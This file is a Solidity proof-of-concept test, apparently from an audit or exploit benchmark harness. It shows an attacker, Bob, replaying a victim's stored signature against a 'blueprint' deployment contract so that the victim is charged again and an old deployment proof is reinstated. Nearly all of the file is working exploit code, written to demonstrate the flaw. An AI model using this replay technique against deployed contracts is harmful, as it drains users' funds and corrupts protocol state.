// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L00_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    address alice;
    address constant BOB = address(0xB0B);
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    uint256 constant COST = 1e18;
    string constant CFG_A = "cfgA_old";
    string constant CFG_B = "cfgB_new";
    string constant SERVER = "app.crestal.network";

    bytes sig1;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(ALICE_PK);
        _victim(alice);
        _attacker(BOB);
        _protocol(FEE_WALLET);
        _measureToken(address(mockToken));

        // admin configures payment token + update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        // Alice funds and approves protocol (normal use)
        mockToken.mint(alice, 100 * COST);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 100 * COST);

        // Alice creates an agent (deployment request)
        vm.prank(alice);
        bytes32 rid = blueprint.createAgentWithToken(projectId, "proposal", dummyAddress, "https://x.io", address(mockToken));

        // worker picks it up
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, rid);

        // Alice update #1 (signed) -> store signature for replay
        sig1 = _sign(projectId, CFG_A);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, rid, CFG_A, sig1);

        // Alice update #2 (signed)
        bytes memory sig2 = _sign(projectId, CFG_B);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, rid, CFG_B, sig2);

        // worker submits proof -> status GeneratedProof
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, rid, "proofNew");
        assertEq(uint256(blueprint.requestDeploymentStatus(rid).status), 5, "not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(rid), "proofNew");

        // ---- ATTACK: Bob replays Alice's first signature verbatim ----
        uint256 aliceBefore = mockToken.balanceOf(alice);
        vm.prank(BOB);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, rid, CFG_A, sig1);

        // status regressed from GeneratedProof back to Pickup
        assertEq(
            uint256(blueprint.requestDeploymentStatus(rid).status),
            2,
            "replay did not reset status to Pickup"
        );
        // Alice was charged again by the replayed call
        assertEq(aliceBefore - mockToken.balanceOf(alice), COST, "victim not charged on replay");

        // worker can now resubmit an OLD proof, overwriting the new one
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, rid, "proofOld");
        assertEq(blueprint.getDeploymentProof(rid), "proofOld", "old proof not reinstated");
    }

    function _sign(bytes32 pid, string memory cfg) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
